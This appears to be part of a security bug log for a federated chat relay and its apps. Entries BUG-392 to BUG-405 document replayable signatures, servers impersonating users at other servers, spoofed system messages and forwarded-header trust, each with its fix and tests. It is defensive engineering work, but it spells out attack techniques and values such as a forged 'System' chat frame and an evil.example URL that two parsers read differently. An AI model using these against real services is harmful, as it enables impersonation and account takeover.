- **Fix**: (a) a person's own fingerprint is shown ONLY in Settings > Account (and the website chat's Account and Identity menu), worked out from the device's own key at startup, never waiting on a frame (app.js calls `hosShowMyFingerprint` once it knows the key); the prompt draws none (`owner.check_my_fp` deleted). (b) Beside it: "Your fingerprint is only ever shown here. A fingerprint in a chat line, a message or a prompt is never yours to read out." (`owner.my_fp_only_here`, with the hint `owner.my_fp_hint`); the prompt and the owner's words say to open Settings > Account on your own device (`owner.check_where_fp`, `owner.fp_needed`). (c) A check prompt is drawn only after its signed action verifies on the device and its signer is the one owner the member list shows (net/owner.rs `gate_check`, chat-owner.js `takeCheck`); anything else draws nothing and is logged; one arriving before the member list waits for it; names pass the honest-name rule or show as a refused name; the relay's answer to an acceptance is no longer drawn in the prompt (the app's own words say whether the server took it, and the relay's words go to the chat as the server's). (d) Every line the relay writes into the chat (a `system` frame, also how its private lines arrive) is drawn as the server's words: under the sender "From this server" on the desktop (engine/friend_code.rs `server_line`), marked "From this server:" before the text on the website (app.js `addServerMessage`).
- **Held by**: `a_check_prompt_is_drawn_only_when_signed_by_the_owner_this_device_knows`, `a_name_in_a_check_prompt_an_honest_relay_could_not_list_is_refused`, `the_check_prompt_shows_no_fingerprint_and_says_where_yours_is`, `a_check_that_comes_before_the_member_list_waits_for_it` (src/gui/pages/server_settings/owner_tests.rs), `settings_account_says_the_fingerprint_is_shown_only_here` (src/gui/pages/settings/own_fingerprint.rs), `a_line_the_server_wrote_is_marked_as_the_servers` (src/engine/friend_code_tests.rs); scripts/tests/owner-chat-web.test.js "H1." (the first demo), "H1 (d)." (the second), "H1 (a).", "H1 (c)." (two), "B." (five forged objects draw nothing).

## BUG-392: a hide whose moderator's connection dropped lost its broadcast, its linked servers' delete, its signed record and the report's decision, and stopped counting as sealing while it still sealed (FIXED 2026-11-21, found 2026-11-21)

**Found by** the owner branch's sixth review (M1, MEDIUM). `hide_and_keep_in` (src/relay/handlers/held.rs) awaited each post's seal on a blocking thread inline in the moderator's own frame handler: a dropped socket cancelled the await, the seal finished on its thread, and everything after it (the `Delete` broadcast, `federation_log::after_delete`, the signed record, the report's decision) was lost; `SealingNow` dropped with the future, so an owner change could begin while the copy was still being sealed; and `seal_package` ran before the held folder's lock with the owner's card read at the hide's start (storage/held.rs).
- **Fix**: reports.rs runs the whole hide and the report's decision as one `tokio::spawn`ed task that owns `SealingNow` and finishes whatever happens to the moderator's connection (the caller awaits the task's handle, which cancels nothing when dropped); `hide_post_in` reads the recipients (`owner_card`) under the held folder's lock at sealing time and seals, puts in place and records under that one lock.
- **Held by**: `a_hide_whose_caller_leaves_midway_still_finishes_everything` (the caller's future dropped mid-hide) and `a_seal_during_a_quick_change_uses_the_recipients_of_then` (src/relay/handlers/held_tests.rs).

## BUG-393: a key whose typed groups did not match was asked again after a server switch on the desktop, and in a new tab on the website (FIXED 2026-11-21, found 2026-11-21)

**Found by** the owner branch's sixth review (L1, LOW). `ReportUi::forget_server` (src/net/report.rs), run on every switch of server (src/gui/connections.rs), reset the whole owner state, refused keys included; the website kept them in sessionStorage, which a new tab does not share. Either gave a ground key a fresh draw, and the words ("until the app restarts", "until this tab is closed") promised more than was built.
- **Fix**: the desktop keeps the refused keys per server and key (`net/owner.rs RefusedKeys`) across a switch until the app restarts; the website keeps them per server and key in localStorage for 24 hours, in every tab (chat-owner.js `saveRefused`); the website's words and hint say 24 hours (`chat_owner.fp_blocked`, `chat_owner.fp_check_hint`).
- **Held by**: `a_refused_key_stays_refused_on_its_server_across_a_switch` (src/engine/owner_tests.rs); scripts/tests/owner-chat-web.test.js "L1.".

## BUG-394: the owner's words allowed reading the groups over this server's own messages and calls, where a relay answers for the person (FIXED 2026-11-21, found 2026-11-21)

**Found by** the owner branch's sixth review (L2, LOW): `owner.fp_compare` said "in person or on a call you trust", which does not rule out a direct message or call through this very server, where a relay listing its own key as "Bea" answers for her.
- **Fix**: the words say "in person, or by a call or message that does not go through this server", and docs/design/hide-and-keep.md lists the channel among the residuals.
- **Held by**: the words themselves (data/i18n/en.json `owner.fp_compare`); nothing in the software can tell which channel the owner used.

## BUG-395: a panic inside a database closure poisoned the relay's writer connection, and every later write panicked until a restart (FIXED 2026-11-21, found 2026-11-21)

**Found by** the owner branch's sixth review (L3, LOW): `Storage::with_conn` and `with_conn_mut` (src/relay/storage/mod.rs) took the writer connection with `lock().unwrap()`.
- **Fix**: `Storage::lock_conn` (src/relay/storage/conn_lock.rs) takes the inner guard of a poisoned lock, rolls back a transaction the panicking closure left open, logs it and clears the poison; `with_conn`, `with_conn_mut` and the civilization stats use it.
- **Held by**: `the_storage_lock_recovers_after_a_panic_inside_the_closure` (src/relay/storage/conn_lock.rs).

## BUG-396: relay text still reached the app's own voice, on both apps: game admin errors, skill verify, friend codes, and a chat frame named "System" (FIXED 2026-11-21, found 2026-11-21)

**Found by** the owner branch's seventh review (H1, HIGH; demos scratchpad critic7/web-unmarked-lines.test.js A, B, C). Website: a `system` frame `__game__:{"type":"game_admin_error"}` went app.js -> chat-game-admin.js `showGameAdminError` -> `addSystemMessage`, drawn unmarked for anyone; `__skill_verify_resp__` drew its note unmarked; `__skill_verify_req__` put relay text in a browser `confirm()`; `friend_code_response` and `friend_code_result` drew relay text in app lines and were taken unasked (the result followed the key it named). Desktop: the app's voice was the sender "System" with an empty key, the chat arm took `from` and `from_name` as sent and rows drew from the name alone, so `{"type":"chat","from":"","from_name":"System"}` was pixel-identical to an app line (and continued one, rows grouping by name); identify allowed the name "System"; `friend_code_response` was taken unasked.
- **Fix**: (a) ONE app voice no network row can carry: desktop `ChatMessage::origin` (`LineOrigin::App`, set only by local code), drawn by `widgets/app_line.rs` with an accent bar and a painted diamond and no sender name; rows group by origin, key and name; the website's `addSystemMessage` draws `.app-line` (the same mark, messages.css) and `addServerMessage` `.server-line`, one line (`serverWords`). (b) The relay refuses the app's and the server's names at identify and on the bot route, in any case and through ASCII lookalikes (core `key_card::reserved_name`, `fold_name`; `honest_name` refuses them too; the website's twin in key-card.js), with words (`live_conns::RESERVED_NAME_REFUSED`). (c) Every relay string is the server's words: game admin errors (status line and chat), skill verify (the request a chat line with Endorse and Not now, no browser dialog), friend codes, upload refusals, the export failure; names in the app's own lines go through `shownName`; a friend-code answer is taken only as the one answer to a request or redeem sent in the last two minutes, else dropped and logged, on both apps.
- **Held by**: scripts/tests/server-voice-web.test.js (demos A, B, C, the marks, friend codes), `the_app_line_carries_a_mark_no_network_row_can` and `only_local_code_writes_the_apps_voice` (src/gui/pages/chat/app_voice_tests.rs, the page drawn headlessly and its shapes read), `a_friend_code_answer_nobody_asked_for_is_dropped` (src/engine/friend_code_tests.rs), `identify_refuses_the_apps_and_servers_names_with_words` (src/relay/handlers/reserved_names_tests.rs, the real relay), `the_apps_and_servers_names_are_nobodys` (key_card.rs) and key-card-web.test.js; the GPU snapshot `chat_app_voice`.

## BUG-397: the website's check prompt drew relay free text through an unsigned item id, and the website could never check an owner change apart from the server that served it (FIXED 2026-11-21, found 2026-11-21)

**Found by** the owner branch's seventh review (M1, MEDIUM: chat-owner.js drew `items[].id` through `owner.check_item_failed`, even on the genuine owner's change, demos G1 and G2; M2, MEDIUM, structural: the website is served by the same server, so a dishonest one can send a page that shows the wrong fingerprint or a `judgeAt` that always matches); and L4 (LOW): `owner.check_answer_ok` and `_refused` said the server's words were in the chat when it sent none.
- **Fix**: owner changes (a handover, a naming or removal of a successor, and a recipient's check and acceptance) happen only in the desktop app, a deliberate parity exception written down in docs/design/hide-and-keep.md and docs/design/key-cards.md. The website keeps Claim ownership (the relay's answer marked) and read-only views in Held copies (who the owner is, the successor, the owner log, and for the owner, in words, why the controls are not there: `chat_owner.desktop_only`); an `owner_change_check` draws one line per round in the app's own words that the desktop app does the check (`chat_owner.check_desktop`), none of the frame, and sends nothing; its own fingerprint display says it is only as trustworthy as the server that sent the page. The words of L4 now say "If it said why". The website parts of BUG-390 to BUG-393 (its pickers, check prompt and refused-key store) are withdrawn with it.
- **Held by**: scripts/tests/owner-chat-web.test.js (rewritten: G1 and G2 as tests, the owner's and an admin's read-only views, nothing signed, begun or fetched, the docs).

## BUG-398: a held copy's destroy, and the expiry sweeps, parked a server worker for as long as the longest seal (FIXED 2026-11-21, found 2026-11-21)

**Found by** the owner branch's seventh review (L1, LOW): the held folder's lock is held across `seal_package`, and `held_destroy_in` (handlers/held.rs) and the expiry sweeps (server_settings_update.rs, relay mod.rs's periodic pass) took it synchronously on the async runtime.
- **Fix**: each runs on `spawn_blocking`.
- **Held by**: `a_destroy_during_a_long_seal_does_not_park_the_runtime` (src/relay/handlers/held_round8_tests.rs: on a one-thread runtime a 50 ms timer fires on time while the destroy waits for the lock).

## BUG-399: a shutdown mid-hide lost the hide's signed record, the report's decision, the broadcast and the linked servers' delete (FIXED 2026-11-21, found 2026-11-21)

**Found by** the owner branch's seventh review (L2, LOW): the hide runs as a spawned task (BUG-392), which a stopping runtime cancels at its next await (handlers/held.rs, reports.rs).
- **Fix**: the owner change slot counts hide tasks (`hiding`, owner.rs `HidingNow`), and graceful shutdown waits for them (`wait_for_hides`, up to 120 s, logged); at start, `complete_unfinished_hides` records the decision of every held post whose report is still open, under the moderator who held it, with words saying it was completed at this start (and that the signed record was lost, when it was: it cannot be signed again), and queues the linked servers' delete again.
- **Held by**: `a_shutdown_waits_for_a_hide_and_a_start_completes_one_cut_short` (src/relay/handlers/held_round8_tests.rs).

## BUG-400: two moderators deciding one words-only report at once made two held items for one post (FIXED 2026-11-21, found 2026-11-21)

**Found by** the owner branch's seventh review (L3, LOW): `hide_post_in` read the post (`post_for_report`) before taking the held folder's lock, so both hides read it and each sealed a copy (a post with files failed the second seal instead).
- **Fix**: `hide_post_in` and `hide_post_waiting_in` read the post under the lock, so the second finds it gone and does nothing.
- **Held by**: `two_moderators_deciding_one_report_at_once_make_one_held_item` (src/relay/handlers/held_round8_tests.rs).

## BUG-401: a chat message's signature was a working credential for the signed request of the same words, and most signed requests could be replayed for five minutes (FIXED 2026-11-20, found 2026-11-20)

**Found by** a review of origin/main (2026-11-20).
- **Symptom**: posting the chat line `account_export` gave anyone who saw that message's signature (the relay that received it, and through federation any relay the same identity uses) a valid `POST /api/account/export` for that person for five minutes, and the same for `bug_vote`, `vault_sync`, `system_profile`, a channel read (`chat_read\n...`), a group read and every other identity-keyed request. Account export, the bug routes, the system profile, the admin stats and federation routes, the market, the group reads and the agents override also took one signature any number of times inside the window, and several accepted a timestamp from the future for ever.
- **Cause**: requests were signed over `purpose\ntimestamp`, the exact bytes a chat message is signed over (`text\ntimestamp`) with the same Dilithium3 key and checked by the same `verify_dilithium_signature`; each route hand-rolled its own freshness check, and most kept no replay memory.
- **Fix**: one request-signing scheme apart from chat: the bytes are `hum/request/v1\n{purpose}\n{timestamp}` (`crates/humanity-protocol/src/signed_request.rs`), checked by one relay function, `src/relay/signed_request.rs` `check` (at most 5 minutes old and 30 seconds ahead, signed as a request, used once through `auth_nonce_fresh` keyed by the route), which every identity-keyed route now calls (the inventory is in `docs/reference/cryptography.md`, the "Signed requests" row). The desktop signs through `net::identity::pq_sign_request` at `next_request_timestamp` (one monotonic clock, so two requests never share a millisecond), the website through `pq.js` `pqSignRequest` (`pqSignMyRequest` in the chat, `getPqSignedAuth` on the standalone pages). A chat text that begins with a signing domain line (`hum/<name>/v<n>` then a newline) is never signed by either client and is refused by the relay, which also stops a chat signature standing in for a report's, a DM inner signature's or any other `hum/...` preimage.
- **Held by**: `src/relay/signed_request_tests.rs` (every route family through its real route: a chat signature over the bare purpose refused, the real request accepted, the same request again refused; seen red with the old preimage and with the replay check removed), `a_chat_line_shaped_like_a_signed_request_is_refused` (chat_access_tests.rs), the crate's `preimages_match_the_shared_fixture` / `no_allowed_chat_text_signs_a_request`, `requests_are_signed_apart_from_chat` (src/net/identity.rs) and `scripts/tests/signed-request-web.test.js`, all against `scripts/tests/fixtures/signed-request-v1.json`.
- **Left as it was, on purpose**: server-to-server words (federation hello, chat and ban lists, the backup host's requests) are signed by a server's own key, never a person's, so no person's chat line can produce them. Several purposes still do not name their target (`bug_status` and `bug_vote` not the bug, `delete_upload` not the file, the vault's `vault_sync` not the method): with each signature now good once, only whoever holds a request before the relay does could aim it elsewhere.

## BUG-402: a signed request or sign-in named no server, so the server that received it could use it at another server as the person (FIXED 2026-11-21, found 2026-11-21)

**Found by** the review of BUG-401's fix (2026-11-21), which confirmed chat and request signatures no longer stand in for each other.
- **Symptom**: (1) any server a person sent a signed request to could replay it at another server inside the five-minute window, before that server's replay memory had seen it. With no action by the person: the desktop's background connections sign a history read for every channel a server lists as federated, so a server listing channels named like another server's members-only rooms read those rooms there as the person; an export sent to one server exported the person from another. (2) A server could open a socket to another server as the person, pass that server's sign-in challenge through to the person's app (which signed any nonce handed to it), return the signature, and BE the person there: run `/link` and redeem the code with its own key, `/revoke`, any moderator or admin command the person's role allowed, and unsigned edits. (3) The replay memory was keyed by the key's hex TEXT, so the same signature with the key upper-cased got a fresh slot (one signature read every group repeatedly; a per-key rate limit and a bug vote counted each spelling anew), and by request text (a channel name a request chose), recorded before the rank check and pruned only past 100,000 entries, so 3,000 requests naming a 1 MB channel held about 3 GB. (4) Purposes named no target: one signature over `vault_sync` or `system_profile` served a PUT, a GET or a DELETE with the body unsigned; a bug vote named no bug; a group read no group; a trade order left out its item id and currency; a review its rating and words; `POST /api/admin/federation` took one purpose for every action. (5) A relay restart forgot the replay memory, so a request first used in the five minutes before worked once more. (6) Profile copies were signed over `profile_v1\n...`, outside the `hum/` domains, so a chat line opening with it was signed in a copy's shape. (7) Round 1 gave pq.js and pq-relay-auth.js the cache-busting versions `?v=2` and `?v=3`, numbers main had already used for the older files.
- **Cause**: the signed bytes held no audience: nothing said which server a signature was for (the way a passkey names its site); the clients took any nonce; the memory and limits read the key as text.
- **Fix**: every signature a person's key makes for a server names it. Requests: `hum/request/v2\n{audience}\n{purpose}\n{timestamp}`; sign-ins: `hum/identify/v2\n{audience}\n{nonce}\n{key}`, the audience the address the app connected to (`audience_of`, the website's `location.host`), never anything the server says; the apps sign only a nonce of a relay's shape. Each relay checks the audience against its own names (`src/relay/audience.rs`: `PUBLIC_HOSTS`, the origins in `ALLOWED_ORIGINS`, `TURN_PUBLIC_HOST`, loopback names only when listening on loopback; a desktop node sets its own), refusing others in words naming both; an HTTP request's claimed audience is its `Host`. Keys are taken only as lowercase hex of a full Dilithium3 key. The replay memory (`src/relay/replay_memory.rs`) holds fixed 16-byte entries under a fixed route tag, recorded only after the cheap checks and the signature, at most 200,000, oldest first. A request older than the relay's start is refused. Purposes name the method and a BLAKE3 hash of any body, the bug, the file, the group, the whole order, the review's rating and words; the admin federation route is deleted. Profile copies open with `hum/profile/v1`. Changed scripts carry `?v=20261121`, and `scripts/tests/fixtures/script-versions.json` pins the bytes each version means (`scripts/record-script-versions.js`).
- **Held by**: `src/relay/audience_tests.rs` (two relays: a request and a sign-in made for A refused by B, in words naming both, and taken by A; a server passing another's challenge through gets no socket and no link code; a request from before a restart refused; an upper-cased key refused), `signed_request_tests.rs` (every route family: the request signed for another server refused, sent plainly or naming that server), `replay_memory.rs` (one key one entry; a flood bounded), `group_reads_tests.rs` (a read signed for one target reads no other), the protocol crate's fixture tests (`signed-request-v2.json`: requests, sign-ins, audiences), `src/net/identity.rs` (`a_sign_in_names_the_address_this_app_opened`), `scripts/tests/signed-request-web.test.js`, `script-versions-web.test.js`, `files-web.test.js`, `trade-page-web.test.js`. Each seen red first (the evidence is in each test's comment).
- **Left as it is, on purpose**: the server that IS the audience receives the signature and can use it there, once; over plain http whoever answers for the name is that name (https is what binds it). Slash commands carry no signature of their own: they run on the socket's identity, proven to this relay by a fresh nonce bound to its name, and anyone able to sign a command could sign the sign-in. The account export and the recovery withdraw and "not me" act on the signer's own account alone, so the key is their target. A home node reached by a public address needs that address in `PUBLIC_HOSTS` set by hand (docs/design/in-app-ops.md logs the missing field).
## BUG-403: relays that shared a name took each other's signatures, a sign-in could name any of a relay's names, the desktop could sign for one server and send to another, and the refusals listed every name (FIXED 2026-11-21, found 2026-11-21)

**Found by** the review of BUG-402's fix (2026-11-21), which confirmed the audience line holds for relays with unique names.
- **Symptom**: (1) Every relay listening on loopback (a dev relay, and also a public relay hardened behind nginx with `BIND_ADDRESS=127.0.0.1`, and a Tor-fronted one) answered to `127.0.0.1:{port}`, `localhost:{port}` and `[::1]:{port}`, and every desktop home node to its loopback names and its LAN address (`192.168.1.5:3210` is common to many households). Through an `ssh -L` tunnel to someone else's relay at `127.0.0.1:3210`, or a malicious home node at a common LAN address, one relay passed another's sign-in challenge through and became the person there. (2) A sign-in could name ANY of a relay's names whatever its socket was opened to (the websocket upgrade's `Host` was never passed on). (3) The desktop read a URL's host by hand while ureq sends by the WHATWG URL parser: `https://evil.example\@victim.example/` was signed for victim.example and sent to evil.example. (4) Every refusal listed all the server's names to anyone who asked, tying an onion address to its clearnet name and showing a home node's LAN address. (5) A self-hoster on a non-default port behind nginx had every signed HTTP request refused (`$host` drops the port) while sign-in worked, and the words misled; `PUBLIC_HOSTS` was undocumented. (6) A slow client clock was refused for that long after every restart, a server clock stepped back refused everything for the step, and the relay unit started before the clock was set. (7) A category suggestion and an agents override named no target. (8) The script-version table recorded only that day's versions, so numbers used before could be taken again, and nothing made versions rise. (9) A home node reached by a public address needed `PUBLIC_HOSTS` set by hand.
- **Cause**: round 2 checked that an audience was one of a relay's names, but some names are not one server's: loopback and LAN addresses are shared by thousands, and the relay gave itself loopback names from its bind address alone; nothing tied a sign-in's audience to its own socket; two parsers read one URL.
- **Fix**: `src/relay/audience.rs` `OwnNames::admit` asks three things of every signature: its audience is exactly the address the request or socket was sent to (the HTTP `Host`; for a sign-in, the upgrade's `Host`, now passed from `ws_handler` as an `Arrival`); it is one of the relay's names; and the client may use it (a loopback name only from a loopback client, a LAN name only from a loopback client or one on that network, the same /24 or /64, the client address being the edge's decision). Loopback names come only behind the dev and test switch `HUMANITY_DEV_LOOPBACK_NAMES=1` (the rigs set it), never from the bind address. Refusals name only the audience signed for, say it is not this server, and say "a different port, or none" when only the port differs; the names go to the log. `audience_of` reads every URL with `url::Url` too and gives no audience when the readings differ (the website's `pqAudienceOf` with `new URL`); a trailing dot gives none. nginx passes `Host $http_host`; `PUBLIC_HOSTS` is documented in SELF-HOSTING.md and written by `provision-vps.sh` (the domains) and `tor-onion-setup.sh` (the onion name). The start is the earlier of the recorded start and now less the time since by a clock that never steps; a request older than the start, long after it, is told "Your clock is behind this server's" with a hint; the relay unit waits for `time-sync.target` (provision-vps.sh, SELF-HOSTING.md, and the drop-in `scripts/systemd-dropins/humanity-relay-time-sync.conf` on every server). `media_suggest:<name hash>:<note hash>` and `agent_override\n{scope}\n{status}`. The version table was backfilled once from main's history (399 versions) and a new version must be a whole number greater than any recorded for its script. The Relays page's Host a node section has a Public address field (words by key, a hint) that sets `PUBLIC_HOSTS` for the hosted node.
- **Held by**: `src/relay/audience_tests.rs` (`a_sign_in_must_name_the_address_its_socket_was_opened_to`, `relays_that_share_a_name_do_not_take_each_others_signatures`, `a_loopback_bound_relay_without_the_dev_switch_refuses_a_loopback_name`, `a_slow_clock_is_told_so_and_a_stepped_back_server_clock_refuses_nothing`, and the round-2 tests now asserting the words never name B's names), `src/relay/audience.rs` tests (no loopback name without the switch; local names only from local clients; the Host rule and words that list no names; the port words), `signed_request_tests.rs` (`suggestions_and_overrides_name_their_targets`), the protocol crate's fixture tests (backslash, trailing dot, IPv4 and IPv6 spellings) and `scripts/tests/signed-request-web.test.js` on the same fixture, `src/net/identity.rs` (`a_url_two_parsers_read_differently_signs_nothing`), `src/gui/pages/files/api_tests.rs`, `src/gui/pages/host_node.rs` (`the_public_address_field_sets_the_relays_names`), `scripts/tests/script-versions-web.test.js` (a reused or lower number refused). Each seen red first (the evidence is in each test's comment).
- **Left as it is, on purpose**: a LAN name without TLS means whichever machine answers at that address on that network: anyone there who can answer for it receives what the apps there sign for it (docs/reference/cryptography.md says so). A home node lists its loopback names explicitly, because its owner's own app connects by loopback; they are taken only from a client on that computer. A node fronted by Tor or a same-computer proxy that does not pass the client's address sees every visitor as local, so such a node lists no loopback name (production relays have none).
- **The passes too (C8, round 4 of the same work, 2026-11-21)**: friend, file and household passes took their server from the did:hum the server sends in `identify_challenge`, so a server claiming another's identity collected the passes the desktop mints for every mutual follow, good at that other server (and a pass withdrawn on the claimant stayed good there, a friendship pass having no end date). Now each names the address the issuer's app opened in an `aud` field (friendship pass v3 `hum/friend/v3`, file pass v2 `hum/file-pass/v2`, household permit v3 `hum/permit/v3`; crates/humanity-protocol/src/pq_crypto.rs, `pass_audience_ok`), and the relay takes one only when `aud` is one of its own names and the presenter may use it (`src/relay/audience.rs` `OwnNames::admit_pass`, the presenter's address from the socket whose frame is handled, `scope_socket` / `presenter_peer`), without requiring it to be the address this connection was opened to. The owner's app on its own home node reached by loopback names the node's Public address, else its LAN address (`host_node.rs` `own_node_pass_name`), so friends elsewhere can present its passes. The apps keep passes and permits under new store keys, so the v2 records are not read and each app's sweep mints v3 passes on its next member list; waiting withdrawals still go out. Held by `a_pass_made_out_at_one_server_is_refused_at_another_that_claims_its_identity` (src/relay/handlers/msg_handlers_pass_tests.rs; seen red with `pass_is_for_here` taken out of `friend_pass`: "made out at B, refused at A" failed), `friends_who_reach_one_server_by_different_names_stay_accepted` (the same file: a pass made out at the domain is taken from a friend on the onion address and the reverse, one made out at the LAN address only from that network; decided 2026-11-21, round 4's question 2; red with the socket's own Host also required), `a_permit_is_taken_only_for_this_relays_own_names` (shared_build_tests.rs; red with `admit_pass` out of `permit_lets_in`), the pq_crypto pins and fixtures (`pq_kat_friend_pass.json`, `file-offer-v1.json`, `permit-note-v1.json`, all regenerated), and the web tests (friend-pass, friend-pass-web, file-transfer-web, file-transfer-chat-web, reach-web, block-web, trade-page-web, second-player, household-judge).

## BUG-404: through a proxy on the relay's own computer every visitor counted as that computer, so a Tor visitor or a written X-Real-IP could use a home node's LAN names; the refusals told which names a relay answers to; a server clock stepped back let requests from before a restart in again; passes on the owner's node handed out its LAN address; a .local name was taken from any private network (FIXED 2026-11-21, found 2026-11-21)

**Found by** the review of BUG-403's fix and the passes (the signed requests' rounds 3 and 4, 2026-11-21): one HIGH, four LOWs.
- **Symptom**: (H1, HIGH) whether a client was on the relay's computer or its local network was read from the address the edge decided for counting (`src/relay/client_addr.rs` `client_ip`): from a trusted proxy (loopback, by default) with no header the client was the proxy's own 127.0.0.1, and any `X-Real-IP` a visitor wrote was believed; and a loopback client could use every LAN name (`audience.rs` `peer_may_use`). A home node always listed its loopback names, the Public address field suggested an onion address, and Tor forwards to 127.0.0.1, so a Tor visitor counted as this computer: LAN and loopback names were open to the internet, and round 2's pass-through came back (an attacker in a cafe answering at a friend's saved LAN address passed the friend's proof on to the node through Tor). The round-3 test `relays_that_share_a_name_do_not_take_each_others_signatures` asserted that very forgery admitted. (L1) the refusal words differed by case (not this connection's address, a different port, not one of the names, the wrong reach) and named the audience, so a prober could learn which names a relay answers to. (L2) the start rule, the earlier of the recorded start and now less the time since, let a clock correct at the start and stepped back since move the start back and take requests from before the restart again. (L3) a pass minted on the owner's own node named its LAN address when it had no public one, handing every friend the household network's address. (L4) the whole 100.64.0.0/10 range counted as one network (any tailnet or carrier customer was local), and a `.local` or one-word name was taken from any private address.
- **Cause**: one address served two questions: who to count (where a trusted proxy's header is right) and where a client is (where only the connection itself can say, and a proxy on the same computer makes everyone local). The rest: membership was asked before reach, each with its own words; the start rule trusted the later wall clock over the earlier; the pass fallback; a network rule written for home LANs applied to carrier ranges.
- **Fix**: reach is decided from the connection's OWN address only (`client_addr.rs` `direct_peer`, decided at the edge before it rewrites the headers and carried as the `DirectPeer` extension to `Arrival::from_parts`): any forwarding header (`X-Real-IP`, `X-Forwarded-For`, `Forwarded`, `Via`) or a trusted proxy that is not this computer makes a connection never local; a loopback connection is this computer only, never a LAN name; a 100.64.0.0/10 address is its own network; a `.local` or one-word name needs the /24 of one of the relay's own LAN addresses. A node with a Public address lists no loopback name (`host_node.rs` `node_public_hosts`), its owner's app connects by the node's LAN address (`running_local_url`), a node for this computer only cannot have one (`plan_start`, in words), and the page says so under the field (`host_node.public_address_note`). Every audience, port or reach refusal is one sentence (`audience.rs` `REFUSED_AS_REACHED`), the detail and the names in the log. The start is the latest any wall clock reading has given, kept in memory and only raised (`signed_request.rs` `StartedAt`), and a clock set back since the start is told so (`SignedRefusal::StartAhead`). A pass on the owner's node names only its first Public address, and none is made without one (`OwnNodePass`, engine/dm.rs `pass_audience`). Tests stand in for a client at another address with a test-only header the edge takes as the connection's own (`client_addr::TEST_RAW_PEER`, compiled only into test builds).
- **Held by**: `src/relay/audience_tests.rs` (`a_forwarded_client_or_a_written_address_is_never_on_the_local_network`: a Tor-style forwarder and a written `X-Real-IP` or `X-Forwarded-For` refused for a LAN name, the onion name taken; `a_loopback_client_is_never_on_the_local_network`; `a_local_name_is_taken_only_from_the_nodes_own_network`; `every_audience_port_or_reach_refusal_has_the_same_words`; `a_request_from_before_a_restart_is_refused_whatever_the_server_clock_did`, three clock histories and the start never moving earlier; `a_slow_clock_is_told_so_and_a_server_clock_set_back_says_so`), `audience.rs` unit tests, `src/gui/pages/host_node.rs` (`a_node_with_a_public_address_lists_no_loopback_name`, `a_pass_minted_on_the_own_node_names_only_its_public_address`, `the_public_address_field_sets_the_relays_names`). Each seen red first (the evidence is in each test's comment).
- **Left as it is, on purpose**: a server whose clock is slow from its start and never set refuses every correct client as from the future, and could take a request from before its restart that looks fresh to it; the relay's unit waits for the clock where `systemd-time-wait-sync` is enabled (docs/admin/SELF-HOSTING.md). A clock fast at the start refuses new requests for as long as it was ahead (the price of never taking an old one). A self-hoster behind nginx who reaches a relay by its LAN name from the LAN gets refused (nginx passes `X-Real-IP`, so the connection is proxied): LAN names are for direct connections.

## BUG-405: a forwarder elsewhere on a home network made every visitor local; "Add to my servers" saved an address the owner's own node refused; a tailnet friend was refused; a bad signature still told which names a relay answers to; one clock reading a year ahead locked every request out until a restart; an http origin added a name (FIXED 2026-11-21, found 2026-11-21)

**Found by** the review of BUG-404's fix (the signed requests' round 5, 2026-11-21): two MEDIUMs, four LOWs; nothing HIGH.
- **Symptom**: (M1) a node with a Public address still listed its LAN address (`src/gui/pages/host_node.rs` `node_public_hosts`), so a forwarder that adds no header and connects from a local address (Tor's HiddenServicePort pointed at the computer's own LAN address; Tor on a router, a Raspberry Pi or a NAS; an frp, ngrok or playit agent on another device; a Whonix gateway) made every visitor local, and round 2's pass-through worked again: an attacker in a cafe answering at a friend's saved LAN address passed the friend's proof on to the node through the forwarder. The docs said a connection through any proxy is never local. (M2, a regression of BUG-404) "Add to my servers" saved `http://127.0.0.1:{port}`, which a node with a Public address no longer answered to, so the owner's sign-in and every signed request his app made there were refused, in words that gave no cause; round 5's LAN-address way in was on no dial path. (L3) a 100.64.0.0/10 address counting as its own network refused every Tailscale friend, whose addresses share no /24 with the node's, against the documented Tailscale route. (L4) the audience was asked before the signature (`src/relay/signed_request.rs` `check_for`) and a failed sign-in had its own words (`audience.rs` `verify_identify`), so a made-up signature for one of a relay's names got "The signature does not match this request." and a guess got the one sentence: which names a relay answers to was still readable. (L5) the start (D6) took every forward wall clock reading for good, and any fresh-looking request made the reading, so one reading a year ahead (a bad time server answer, a date typed wrong) refused every signed request until a restart. (L6) an `http://` origin in `ALLOWED_ORIGINS` added a name, where docs/reference/cryptography.md said https only; and the H1 test's written-header asserts were sent from 127.0.0.1, so the loopback rule refused them and they passed without the header rule.
- **Cause**: a forwarder that adds no header hands its visitors over from ITS address, so wherever it stands the names that address may use are open to everyone it forwards, and round 5 closed only the loopback case; the owner's app had no way in that did not share the main port with the forwarders; one carrier range served two different networks; the refusal words were made one but the check's order and the sign-in's words were not; a forward step of the clock and a correction of a slow clock look alike for one reading.
- **Fix**: (M1) beside a public name a node lists no loopback name and no LAN name unless its owner ticks "Also answer on my local network", whose words say exactly what that risks; a network node never lists a loopback name; the relay's log warns when its names mix a public name with a local-network one; SELF-HOSTING.md and the page say a forwarder must point at 127.0.0.1 on this computer, and why. (M2) THE OWNER'S DOOR: every node the page starts also listens on 127.0.0.1 at its port and one (`OWNER_PORT`, `audience::owner_port_for`), taking the door's names there alone, from a connection with no forwarding header, for the owner's key alone (`HUMANITY_OWNER_ADMIN_KEY`, `OwnNames::admit_signer`), never a pass's; the main port never takes them and the door takes no other. "Add to my servers", the "On this computer" row and `running_local_url` give the door (`add_to_my_servers`, `owner_url`); the door's port is test-bound before start and named in words when busy. Chosen over the public name because an onion address or a port forward is often not reachable from the computer itself and the app's many ways of talking to a server would each need telling to dial loopback; a door works with all of them unchanged. A node for this computer only may now have a public address. (L3) `ON_TAILNET=1` (the page's "This computer is on a Tailscale network") makes the whole range one network; without it an address there is its own. (L4) the audience and the signature are both decided before either answer is given, the signature verified whatever the audience, and a failed signature or sign-in is the one sentence with the audience's code and status (`REFUSED_AS_REACHED`, now worded for both); the residual (a prober's own key, `server_did`, `/health`) is in cryptography.md. (L5) only the relay's own clock readings move the start, and a forward step is the start at once (nothing older is taken) but counts for good only once the clock has held it an hour by the clock that never steps (`StartedAt::reading`, `CLOCK_STEP_CONFIRM_MS`); the start check now runs after the audience and the signature; `StartAhead`'s words say a restart clears it. (L6) only `https://` origins add names, unless the dev switch is on; the H1 test's cases each pin their own rule and are all checked before it fails. The page's settings moved into one `HostNodeSettings` (gui/mod.rs sits at its size budget).
